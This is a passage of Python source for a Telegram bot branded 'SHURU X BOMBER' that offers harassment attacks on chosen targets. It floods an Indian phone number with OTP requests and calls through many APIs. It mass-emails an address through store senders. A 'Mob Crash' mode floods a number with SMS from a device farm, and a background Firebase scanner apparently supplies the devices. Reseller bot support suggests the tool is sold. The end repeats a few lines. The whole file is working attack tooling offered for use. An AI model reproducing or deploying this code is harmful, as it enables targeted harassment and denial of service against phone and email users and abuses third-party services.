        f"📞 <b>𝗖𝗔𝗟𝗟 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        "<code>────────────────────────────</code>\n"
        f"📡 <b>{apis:,}</b> live APIs  •  🔥 <b>5× HIT / API</b>\n\n"
        f"📱 Target ka <b>10 digit number</b> bhejo:\n"
        f"<i>Example: 8850039103</i>",
        parse_mode="HTML")

@R.message(S.otp_number)
@R.message(S.call_number)
async def bomb_got_number(msg: Message, state: FSMContext):
    num = _bomber_norm(msg.text)
    if len(num) != 10 or num[0] not in "6789":
        await msg.answer("❌ Valid 10 digit Indian number bhejo (6/7/8/9 se start).", parse_mode="HTML")
        return
    fsd = await state.get_data()
    kind = fsd.get("bomb_kind", "otp")
    await state.update_data(number=num)
    await state.set_state(S.call_duration if kind == "call" else S.otp_duration)
    icon = "📞" if kind == "call" else "💥"
    name = "CALL BOMBER" if kind == "call" else "OTP BOMBER"
    apis = _bomb_api_count(kind)
    await msg.answer(
        f"{icon} <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {name}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{num}</code>\n"
        f"<code>│</code> 📡 <b>APIs</b>   ▸ <b>{apis:,}</b> live\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        f"⏱ <b>Duration chuno — utni der tak continuous firing hogi:</b>\n"
        f"<i>Ya seconds type karo (min 10). Example: 60</i>",
        parse_mode="HTML", reply_markup=bomb_duration_kb(kind))

@R.callback_query(F.data.startswith("bomb:dur:"))
async def bomb_duration_selected(cq: CallbackQuery, state: FSMContext):
    part = cq.data.split("bomb:dur:", 1)[1]
    fsd = await state.get_data()
    num = fsd.get("number", "")
    kind = fsd.get("bomb_kind", "otp")
    if not num:
        await cq.answer("⚠️ Pehle phone number bhejo!", show_alert=True)
        await state.set_state(S.call_number if kind == "call" else S.otp_number)
        return
    if part == "custom":
        await state.set_state(S.call_duration if kind == "call" else S.otp_duration)
        await cq.message.edit_text(
            f"✍️ <b>𝗖𝗨𝗦𝗧𝗢𝗠 𝗧𝗜𝗠𝗘</b>\n"
            "<code>────────────────────────────</code>\n"
            f"🎯 Target ▸ <code>{num}</code>\n\n"
            f"⏱ Duration <b>seconds</b> me bhejo <i>(min 10)</i>:\n"
            f"<i>Example: 90</i>",
            parse_mode="HTML")
        await cq.answer()
        return
    try:
        secs = int(part)
    except Exception:
        await cq.answer("❌ Invalid duration!", show_alert=True)
        return
    ans = asyncio.create_task(_safe_answer(cq, "🔥 Launching..."))
    await cq.message.edit_text(
        f"🚀 <b>𝗕𝗢𝗠𝗕𝗘𝗥 𝗟𝗔𝗨𝗡𝗖𝗛𝗘𝗗</b>\n"
        "<code>────────────────────────────</code>\n"
        f"🎯 <b>{num}</b>  •  ⏱ <b>{fmt_duration(secs)}</b>\n"
        f"🔥 <b>5× HIT / API</b>  •  📡 <b>{_bomb_api_count(kind):,}</b> APIs\n\n"
        f"<i>Live fire report niche aa rahi hai 👇</i>",
        parse_mode="HTML")
    await asyncio.gather(ans, return_exceptions=True)
    await state.clear()
    await _launch_bomber(cq.bot, cq.message.chat.id, num, secs, kind)

@R.message(S.otp_duration)
@R.message(S.call_duration)
async def bomb_got_duration(msg: Message, state: FSMContext):
    try:
        secs = int(re.sub(r"[^0-9]", "", msg.text or "0"))
        assert secs >= 10
    except Exception:
        await msg.answer("❌ Valid seconds bhejo (min 10). Example: 60", parse_mode="HTML")
        return
    fsd = await state.get_data()
    kind = fsd.get("bomb_kind", "otp")
    num = fsd.get("number", "")
    await state.clear()
    if not num:
        await msg.answer("⚠️ Number lost — phir se start karo.", parse_mode="HTML")
        return
    await _launch_bomber(msg.bot, msg.chat.id, num, secs, kind)

@R.message(F.text.func(lambda t: "ꜱᴛᴏᴘ" in (t or "") or "sᴛᴏᴘ" in (t or "") or "STOP" in (t or "").upper()))
async def bomb_stop_btn(msg: Message, state: FSMContext):
    BOMBER_STOP[msg.chat.id] = True
    GMAIL_STOP[msg.chat.id] = True
    for s_obj in USER_SESSIONS.values():
        s_obj.cancelled = True
    await msg.answer(
        "🛑 <b>STOP 𝗦𝗜𝗚𝗡𝗔𝗟 𝗦𝗘𝗡𝗧!</b>\n"
        "<code>────────────────────────────</code>\n"
        "Saare engines ko brake laga diya gaya hai.",
        parse_mode="HTML", reply_markup=default_reply_keyboard())

# ================= GMAIL BOMBER (BULK MAIL ENGINE) =================
_EMAIL_RE = re.compile(r"^[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}$")


def gmail_duration_kb() -> InlineKeyboardMarkup:
    opts = [
        ("⚡ 30 s", 30), ("🔥 1 ᴍɪɴ", 60),
        ("🚀 3 ᴍɪɴ", 180), ("💥 5 ᴍɪɴ", 300),
        ("⚡ 10 ᴍɪɴ", 600), ("⏱ 30 ᴍɪɴ", 1800),
    ]
    rows = []
    for i in range(0, len(opts), 2):
        rows.append([
            InlineKeyboardButton(text=lbl, callback_data=f"gmail:dur:{secs}", style="success" if secs == 60 else "primary")
            for lbl, secs in opts[i:i + 2]
        ])
    rows.append([
        InlineKeyboardButton(text="✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ", callback_data="gmail:dur:custom", style="primary"),
        InlineKeyboardButton(text="❌ Cᴀɴᴄᴇʟ", callback_data="user:home", style="danger")
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)


async def _launch_gmail(bot: Bot, chat_id: int, email: str, secs: int):
    secs = max(10, int(secs))
    prog = await bot.send_message(
        chat_id,
        f"📧 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ 𝗚𝗠𝗔𝗜𝗟 𝗕𝗢𝗠𝗕𝗘𝗥  {ui_spark()}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 📮 <b>Target</b> ▸ <code>{email}</code>\n"
        f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>5× HIT / SENDER</b>\n"
        f"<code>│</code> 🏬 <b>Senders</b>▸ <b>{sender_count()}</b> stores\n"
        f"<code>│</code> ⏱ <b>Timer</b>  ▸ <b>{secs}s</b>\n"
        "<code>╰──────────────────────────╯</code>\n"
        f"{ui_frame()} <i>Mail engine ignition...</i>",
        parse_mode="HTML")
    asyncio.create_task(run_gmail_bomber(bot, chat_id, prog.message_id, email, secs))
    log.info(f"[GMAIL] start target={email} dur={secs}s")


@R.callback_query(F.data == "bomb:gmail")
async def bomb_gmail_open(cq: CallbackQuery, state: FSMContext):
    await state.set_state(S.gmail_addr)
    await state.update_data(bomb_kind="gmail")
    await asyncio.gather(_safe_answer(cq), _try(_edit_card(
        cq,
        f"📧 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ 𝗚𝗠𝗔𝗜𝗟 𝗕𝗢𝗠𝗕𝗘𝗥  {ui_spark()}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 🏬 <b>Senders</b> ▸ <b>{sender_count()}</b> live stores\n"
        f"<code>│</code> 🔥 <b>Power</b>   ▸ <b>5× HIT / SENDER</b>\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        "📮 Target ka <b>email address</b> bhejo:\n"
        "<i>Example: target@gmail.com</i>",
        InlineKeyboardMarkup(inline_keyboard=[]))))

@R.message(F.text.contains("ɢᴍᴀɪʟ") & F.text.contains("ʙᴏᴍʙᴇʀ"))
async def bomb_gmail_btn(msg: Message, state: FSMContext):
    await state.set_state(S.gmail_addr)
    await state.update_data(bomb_kind="gmail")
    await msg.answer(
        f"📧 <b>𝗚𝗠𝗔𝗜𝗟 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        "<code>────────────────────────────</code>\n"
        f"🏬 <b>{sender_count()}</b> live senders  •  🔥 <b>5× HIT / SENDER</b>\n\n"
        "📮 Target ka <b>email address</b> bhejo:\n"
        "<i>Example: target@gmail.com</i>",
        parse_mode="HTML")

@R.message(S.gmail_addr)
async def gmail_got_addr(msg: Message, state: FSMContext):
    email = (msg.text or "").strip()
    if not _EMAIL_RE.match(email):
        await msg.answer("❌ Valid email bhejo (e.g. target@gmail.com).", parse_mode="HTML")
        return
    await state.update_data(gmail=email)
    await state.set_state(S.gmail_duration)
    await msg.answer(
        f"✅ <b>Mail target locked</b> ▸ <code>{email}</code>\n"
        f"⏱ <b>𝗗𝗨𝗥𝗔𝗧𝗜𝗢𝗡 𝗖𝗛𝗨𝗡𝗢</b>\n"
        "<code>────────────────────────────</code>\n"
        f"<blockquote>🔥 Jitni der timer set karoge, utni der tak saare senders bulk mails fire karenge.</blockquote>\n"
        f"<i>Ya seconds type karo (min 10). Example: 60</i>",
        parse_mode="HTML", reply_markup=gmail_duration_kb())

@R.callback_query(F.data.startswith("gmail:dur:"))
async def gmail_duration_selected(cq: CallbackQuery, state: FSMContext):
    part = cq.data.split("gmail:dur:", 1)[1]
    fsd = await state.get_data()
    email = fsd.get("gmail", "")
    if not email:
        await cq.answer("⚠️ Pehle email bhejo!", show_alert=True)
        await state.set_state(S.gmail_addr)
        return
    if part == "custom":
        await state.set_state(S.gmail_duration)
        await cq.message.edit_text(
            f"✍️ <b>𝗖𝗨𝗦𝗧𝗢𝗠 𝗧𝗜𝗠𝗘</b>\n"
            "<code>────────────────────────────</code>\n"
            f"📮 Target ▸ <code>{email}</code>\n\n"
            f"⏱ Duration <b>seconds</b> me bhejo <i>(min 10)</i>:\n"
            f"<i>Example: 90</i>",
            parse_mode="HTML")
        await cq.answer()
        return
    try:
        secs = int(part)
    except Exception:
        await cq.answer("❌ Invalid duration!", show_alert=True)
        return
    await cq.answer("📧 Launching Gmail bomber...")
    await cq.message.edit_text(
        f"🚀 <b>𝗚𝗠𝗔𝗜𝗟 𝗕𝗢𝗠𝗕𝗘𝗥 𝗟𝗔𝗨𝗡𝗖𝗛𝗘𝗗</b>\n"
        "<code>────────────────────────────</code>\n"
        f"📮 <b>{email}</b>  •  ⏱ <b>{fmt_duration(secs)}</b>\n"
        f"🔥 <b>5× HIT / SENDER</b>  •  🏬 <b>{sender_count()}</b> senders\n\n"
        f"<i>Live mail report niche aa rahi hai 👇</i>",
        parse_mode="HTML")
    await state.clear()
    await _launch_gmail(cq.bot, cq.message.chat.id, email, secs)

@R.message(S.gmail_duration)
async def gmail_got_duration(msg: Message, state: FSMContext):
    try:
        secs = int(re.sub(r"[^0-9]", "", msg.text or "0"))
        assert secs >= 10
    except Exception:
        await msg.answer("❌ Valid seconds bhejo (min 10). Example: 60", parse_mode="HTML")
        return
    fsd = await state.get_data()
    email = fsd.get("gmail", "")
    await state.clear()
    if not email:
        await msg.answer("⚠️ Email lost — phir se start karo.", parse_mode="HTML")
        return
    await _launch_gmail(msg.bot, msg.chat.id, email, secs)

async def _edit_card(cq: CallbackQuery, text: str, markup=None):
    """Purani message ko edit karo (send se 2x fast); media ho to caption edit."""
    try:
        await cq.message.edit_text(text, parse_mode="HTML", reply_markup=markup)
    except Exception:
        try:
            await cq.message.edit_caption(caption=text, parse_mode="HTML", reply_markup=markup)
        except Exception:
            try:
                await cq.message.answer(text, parse_mode="HTML", reply_markup=markup)
            except Exception:
                pass


async def _try(awaitable):
    """Kisi bhi awaitable ko safely chalao (gather ke liye)."""
    try:
        return await awaitable
    except Exception:
        return None


async def _safe_answer(cq: CallbackQuery, text: str = None, show_alert: bool = False):
    """Callback spinner band karo — error ho to bhi handler na ruke."""
    try:
        if text:
            await cq.answer(text, show_alert=show_alert)
        else:
            await cq.answer()
    except Exception:
        pass


# ================= 🧨 MOB CRASH — PHONE FREEZER =================
CRASH_TASKS: dict = {}   # chat_id -> asyncio.Task (per chat ek crash)


def _crash_card(mode_key: str = CRASH_DEFAULT) -> str:
    _lanes, _ = build_lanes(mode_key)
    max_lanes = len(build_lanes("nuke")[0])
    return (
        f"☠️ <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗠𝗢𝗕 𝗖𝗥𝗔𝗦𝗛</b> ☠️\n"
        f"<blockquote>💀 <b>𝗣𝗛𝗢𝗡𝗘 𝗙𝗥𝗘𝗘𝗭𝗘𝗥</b> ▸ 𝗥𝗘𝗔𝗖𝗧𝗢𝗥 𝗢𝗡𝗟𝗜𝗡𝗘</blockquote>\n"
        + hud([
            f"📡 LANES    ▸ {max_lanes}",
            f"🧵 THREADS  ▸ 96 – 360",
            f"💥 PAYLOAD  ▸ 3× – 8×",
            f"📲 SIM FARM ▸ {len(get_cached_devices()):,} devices",
            f"⚙ MODES    ▸ HARD / INSANE / NUKE",
        ]) + "\n"
        f"▸ auto dead-lane prune  •  ▸ 0 cooldown  •  ▸ background engine\n\n"
        f"📱 Target ka <b>10 digit mobile number</b> bhejo:\n"
        f"<i>Example: 8850039103</i>"
    )


def crash_mode_kb() -> InlineKeyboardMarkup:
    rows = []
    styles = {"hard": "success", "insane": "primary", "nuke": "danger"}
    for key, cfg in CRASH_MODES.items():
        _lanes, _ = build_lanes(key)
        rows.append([InlineKeyboardButton(
            text=f"{cfg['label']}  ▸  {cfg['workers']} THREADS  •  {len(_lanes)} LANES",
            callback_data=f"crash:mode:{key}",
            style=styles.get(key, "primary"))])
    rows.append([InlineKeyboardButton(text="❌ Cᴀɴᴄᴇʟ", callback_data="user:home", style="danger")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def crash_duration_kb(mode_key: str) -> InlineKeyboardMarkup:
    opts = [
        ("⚡ 30 s", 30), ("🔥 1 ᴍɪɴ", 60),
        ("🚀 3 ᴍɪɴ", 180), ("💥 5 ᴍɪɴ", 300),
        ("🧨 10 ᴍɪɴ", 600), ("☠️ 30 ᴍɪɴ", 1800),
    ]
    rows = []
    for i in range(0, len(opts), 2):
        rows.append([InlineKeyboardButton(
            text=lbl, callback_data=f"crash:dur:{secs}",
            style="danger" if secs >= 600 else "success" if secs == 60 else "primary")
            for lbl, secs in opts[i:i + 2]])
    rows.append([
        InlineKeyboardButton(text="✍️ Cᴜsᴛᴏᴍ Tɪᴍᴇ", callback_data="crash:dur:custom", style="primary"),
        InlineKeyboardButton(text="🔙 Bᴀᴄᴋ", callback_data="crash:open", style="danger"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)


async def _provide_devices():
    """Scanner cache se devices; empty ho to live scan (farm storm ke liye)."""
    try:
        devs = get_cached_devices()
        if not devs:
            devs = await get_all_online_devices(load())
        return devs or []
    except Exception as e:
        log.warning(f"[MOB CRASH] device fetch failed: {e}")
        return []


async def _crash_runner(bot, chat_id, progress_id, num, secs, mode):
    """Engine ko background me chalata hai + stats save karta hai."""
    cfg = CRASH_MODES.get(mode, CRASH_MODES[CRASH_DEFAULT])
    try:
        hits, _fails, farm = await run_mobcrash(
            bot, chat_id, progress_id, num, secs, mode,
            device_provider=_provide_devices,
            device_sender=send_sms_via_device,
            farm_message="💀 BRIJESH X",
            farm_hits=cfg.get("farm_hits", 1),
        )
    except Exception as e:
        log.error(f"[MOB CRASH] engine error: {e}")
        return
    try:
        d = load()
        st = d.setdefault("stats", {})
        st["crash_runs"] = st.get("crash_runs", 0) + 1
        st["crash_hits"] = st.get("crash_hits", 0) + int(hits)
        st["crash_farm"] = st.get("crash_farm", 0) + int(farm)
        st["crash_best"] = max(st.get("crash_best", 0), int(hits) + int(farm))
        st["total_sent"] = st.get("total_sent", 0) + int(farm)
        save(d)
    except Exception as e:
        log.error(f"[MOB CRASH] stats save error: {e}")
    log.info(f"[MOB CRASH] done target={num} mode={mode} api_hits={hits} farm_sms={farm}")


def _boot_text(num, cfg, lanes, secs, pct, step):
    return (
        f"☠️ <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗠𝗢𝗕 𝗖𝗥𝗔𝗦𝗛</b> ☠️\n"
        f"{cfg['label']} ▸ <b>𝗥𝗘𝗔𝗖𝗧𝗢𝗥 𝗕𝗢𝗢𝗧</b>\n"
        + hud([
            f"☠ TARGET  ▸ {num}",
            f"🧵 THREADS ▸ {cfg['workers']}",
            f"📡 LANES   ▸ {lanes}",
            f"⏱ BURN    ▸ {secs}s",
        ]) + "\n\n"
        f"<b>BOOT</b> <code>{heat_bar(pct / 100.0)}</code> <b>{pct}%</b>\n"
        f"▸ {step}"
    )


async def _launch_crash(bot: Bot, chat_id: int, num: str, secs: int, mode: str, src_msg=None):
    """Lightning launch: engine turant start, card ek hi edit me (koi sleep nahi)."""
    cfg = CRASH_MODES.get(mode, CRASH_MODES[CRASH_DEFAULT])
    _lanes, _ = build_lanes(mode)
    lanes = len(_lanes)
    secs = max(10, int(secs))
    boot = _boot_text(num, cfg, lanes, secs, 100, "IGNITION ▸ STORM STARTED 💀")

    old = CRASH_TASKS.pop(chat_id, None)
    if old and not old.done():
        old.cancel()

    if src_msg is not None:
        # storm pehle, card edit baad me
        CRASH_TASKS[chat_id] = asyncio.create_task(
            _crash_runner(bot, chat_id, src_msg.message_id, num, secs, mode))
        try:
            await src_msg.edit_text(boot, parse_mode="HTML",
                                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[]))
        except Exception:
            pass
    else:
        prog = await bot.send_message(chat_id, boot, parse_mode="HTML")
        CRASH_TASKS[chat_id] = asyncio.create_task(
            _crash_runner(bot, chat_id, prog.message_id, num, secs, mode))
    log.info(f"[MOB CRASH] launch target={num} mode={mode} dur={secs}s lanes={lanes}")


@R.callback_query(F.data == "crash:open")
async def crash_open(cq: CallbackQuery, state: FSMContext):
    await state.set_state(S.crash_number)
    await state.update_data(crash_mode=CRASH_DEFAULT)
    # ⚡ answer + card ek saath (parallel) — latency half
    await asyncio.gather(
        _safe_answer(cq),
        _edit_card(cq, _crash_card(), InlineKeyboardMarkup(inline_keyboard=[])),
    )


@R.message(S.crash_number)
async def crash_got_number(msg: Message, state: FSMContext):
    num = _bomber_norm(msg.text)
    if len(num) != 10 or num[0] not in "6789":
        await msg.answer("❌ Valid 10 digit Indian number bhejo (6/7/8/9 se start).",
                         parse_mode="HTML")
        return
    await state.update_data(crash_num=num)
    await state.set_state(S.crash_mode)
    _lanes, _ = build_lanes(CRASH_DEFAULT)
    lanes = len(_lanes)
    await msg.answer(
        f"🎯 <b>𝗧𝗔𝗥𝗚𝗘𝗧 𝗟𝗢𝗖𝗞𝗘𝗗</b>\n"
        + hud([
            f"☠ TARGET  ▸ {num}",
            f"📡 LANES   ▸ {lanes} (max {len(build_lanes('nuke')[0])})",
            f"🧵 THREADS ▸ up to 320",
            f"💥 SAVED   ▸ target cached",
        ]) + "\n"
        f"💀 <b>𝗖𝗥𝗔𝗦𝗛 𝗜𝗡𝗧𝗘𝗡𝗦𝗜𝗧𝗬 chuno:</b>\n"
        f"<i>⚡ HARD = normal freeze  •  🔥 INSANE = heavy hang  •  ☠️ NUKE = full dead</i>",
        parse_mode="HTML", reply_markup=crash_mode_kb())


@R.callback_query(F.data.startswith("crash:mode:"))
async def crash_mode_selected(cq: CallbackQuery, state: FSMContext):
    ans = asyncio.create_task(_safe_answer(cq))  # ⚡ turant
    mode = cq.data.split("crash:mode:", 1)[1]
    cfg = CRASH_MODES.get(mode)
    if not cfg:
        await cq.answer("❌ Invalid mode!", show_alert=True)
        return
    fsd = await state.get_data()
    num = fsd.get("crash_num", "")
    if not num:
        await cq.answer("⚠️ Pehle number bhejo!", show_alert=True)
        await state.set_state(S.crash_number)
        return
    await state.update_data(crash_mode=mode)
    await state.set_state(S.crash_duration)
    _lanes, _ = build_lanes(mode)
    lanes = len(_lanes)
    await cq.message.edit_text(
        f"{cfg['label']} <b>𝗠𝗢𝗕 𝗖𝗥𝗔𝗦𝗛</b> ▸ <b>𝗔𝗥𝗠𝗘𝗗</b>\n"
        + hud([
            f"☠ TARGET  ▸ {num}",
            f"🧵 THREADS ▸ {cfg['workers']}",
            f"📡 LANES   ▸ {lanes}",
            f"💥 PAYLOAD ▸ {cfg['hits']}x / lane",
            f"🧬 FORMATS ▸ {len(cfg['variants'])}",
        ]) + "\n"
        f"⏱ <b>𝗕𝗨𝗥𝗡 𝗧𝗜𝗠𝗘 chuno:</b>\n"
        f"<i>Ya seconds type karo (min 10). Example: 90</i>",
        parse_mode="HTML", reply_markup=crash_duration_kb(mode))
    await asyncio.gather(ans, return_exceptions=True)


@R.callback_query(F.data.startswith("crash:dur:"))
async def crash_duration_selected(cq: CallbackQuery, state: FSMContext):
    part = cq.data.split("crash:dur:", 1)[1]
    fsd = await state.get_data()
    num = fsd.get("crash_num", "")
    mode = fsd.get("crash_mode", CRASH_DEFAULT)
    if not num:
        await cq.answer("⚠️ Pehle number bhejo!", show_alert=True)
        await state.set_state(S.crash_number)
        return
    cfg = CRASH_MODES.get(mode, CRASH_MODES[CRASH_DEFAULT])
    if part == "custom":
        await state.set_state(S.crash_duration)
        await cq.message.edit_text(
            f"✍️ <b>𝗖𝗨𝗦𝗧𝗢𝗠 𝗧𝗜𝗠𝗘</b>\n"
            "<code>────────────────────────────</code>\n"
            f"🎯 Target ▸ <code>{num}</code>  •  {cfg['label']}\n\n"
            f"⏱ Duration <b>seconds</b> me bhejo <i>(min 10)</i>:\n"
            f"<i>Example: 90</i>",
            parse_mode="HTML")
        await cq.answer()
        return
    try:
        secs = int(part)
    except Exception:
        await cq.answer("❌ Invalid duration!", show_alert=True)
        return
    await state.clear()
    await asyncio.gather(
        _safe_answer(cq, "☠️ Storm launching..."),
        _try(_launch_crash(cq.bot, cq.message.chat.id, num, secs, mode, src_msg=cq.message)),
    )


@R.message(S.crash_duration)
async def crash_got_duration(msg: Message, state: FSMContext):
    try:
        secs = int(re.sub(r"[^0-9]", "", msg.text or "0"))
        assert secs >= 10
    except Exception:
        await msg.answer("❌ Valid seconds bhejo (min 10). Example: 90", parse_mode="HTML")
        return
    fsd = await state.get_data()
    num = fsd.get("crash_num", "")
    mode = fsd.get("crash_mode", CRASH_DEFAULT)
    await state.clear()
    if not num:
        await msg.answer("⚠️ Number lost — phir se Mob Crash start karo.", parse_mode="HTML")
        return
    await _launch_crash(msg.bot, msg.chat.id, num, secs, mode)


@R.message(F.text.func(lambda t: "ᴄʀᴀsʜ" in (t or "") or "ᴄʀᴀꜱʜ" in (t or "") or "CRASH" in (t or "").upper()))
async def crash_reply_btn(msg: Message, state: FSMContext):
    """Reply-keyboard ka 🧨 Mob Crash button."""
    await state.set_state(S.crash_number)
    await state.update_data(crash_mode=CRASH_DEFAULT)
    await msg.answer(_crash_card(), parse_mode="HTML",
                     reply_markup=default_reply_keyboard())


class SpeedMiddleware(BaseMiddleware):
    """Har update ka time naape; 1.2s se slow ho to log kare."""
    async def __call__(self, handler, event, data):
        t0 = time.time()
        try:
            return await handler(event, data)
        finally:
            ms = (time.time() - t0) * 1000
            if ms > 1200:
                log.info(f"[SLOW] {type(event).__name__} {ms:.0f}ms")


async def main():
    # timeout 60s default -> 12s; keep-alive 5 min (idle ke baad bhi TCP/TLS reuse)
    session = AiohttpSession(timeout=12, limit=200)
    try:
        session._connector_init["keepalive_timeout"] = 300
        session._connector_init["enable_cleanup_closed"] = True
    except Exception:
        pass
    bot = Bot(token=BOT_TOKEN, session=session)
    dp = Dispatcher(storage=MemoryStorage())
    R.callback_query.middleware(SpeedMiddleware())
    R.message.middleware(SpeedMiddleware())
    dp.include_router(R)
    try:
        me = await bot.get_me()
    except TelegramUnauthorizedError:
        log.error("❌ [UNAUTHORIZED] BOT_TOKEN invalid / expired hai! Kripya @BotFather se valid token lein aur main.py me update karein.")
        await bot.session.close()
        return
    except Exception as e:
        log.error(f"❌ Telegram connection failed: {e}")
        await bot.session.close()
        return
    log.info(f"@{me.username} — SMS Blast Bot {_VERSION} started!")

    scanner_task = asyncio.create_task(background_firebase_scanner(bot))
    log.info("Background scanner task created")
    # Restart any saved reseller bots
    asyncio.create_task(restart_reseller_bots())
    log.info("Reseller bots restart initiated")

    try:
        await bot.send_message(
            MAIN_OWNER,
            f"╭━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╮\n"
            f"┃  ⚡ 𝐒𝐇𝐔𝐑𝐔 𝐁𝐋𝐀𝐒𝐓 𝐎𝐍𝐋𝐈𝐍𝐄 ⚡  \n"
            f"┃     ✦ ᴇɴɢɪɴᴇ ᴀᴄᴛɪᴠᴀᴛᴇᴅ ✦     \n"
            f"╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
            f"┌── ⟨ 🚀 𝐒𝐄𝐑𝐕𝐈𝐂𝐄 𝐒𝐓𝐀𝐓𝐔𝐒 ⟩ ──────┐\n"
            f"│ 🤖 𝐁𝐨𝐭        : @{me.username}\n"
            f"│ 🕒 𝐒𝐭𝐚𝐫𝐭𝐞𝐝    : <code>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>\n"
            f"│ 🔄 𝐒𝐜𝐚𝐧𝐧𝐞𝐫    : 🟢 𝐀𝐮𝐭𝐨-𝐒𝐜𝐚𝐧 𝐀𝐜𝐭𝐢𝐯𝐞\n"
            f"│ ⚡ 𝐌𝐨𝐝𝐞       : ✦ 𝐔𝐥𝐭𝐫𝐚 𝐌𝐮𝐥𝐭𝐢-𝐓𝐡𝐫𝐞𝐚𝐝 ✦\n"
            f"│ 👥 𝐂𝐨𝐧𝐜𝐮𝐫𝐫𝐞𝐧𝐭 : 1000+ 𝐔𝐬𝐞𝐫𝐬\n"
            f"│ 📹 𝐕𝐢𝐝𝐞𝐨 𝐔𝐈   : 🟢 𝟏𝟎𝟎% 𝐀𝐜𝐭𝐢𝐯𝐞\n"
            f"└───────────────────────────────┘\n\n"
            f"👑 <b>Owner:</b> {SUPER_ADMIN_NAME}",
            parse_mode="HTML"
        )
    except Exception as e:
        log.warning(f"Owner notify: {e}")

    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    finally:
        await bot.session.close()

if __name__ == "__main__":
    asyncio.run(main())

#🗿 Bot Developer - @SHURU_33
#🔰 Developer Channel - @Modsnew
.session.close()

if __name__ == "__main__":
    asyncio.run(main())

#🗿 Bot Developer - @SHURU_33
#🔰 Developer Channel - @Modsnew

#🗿 Bot Developer - @BRIJESH_21
#🔰 Developer Channel - @Modsnew
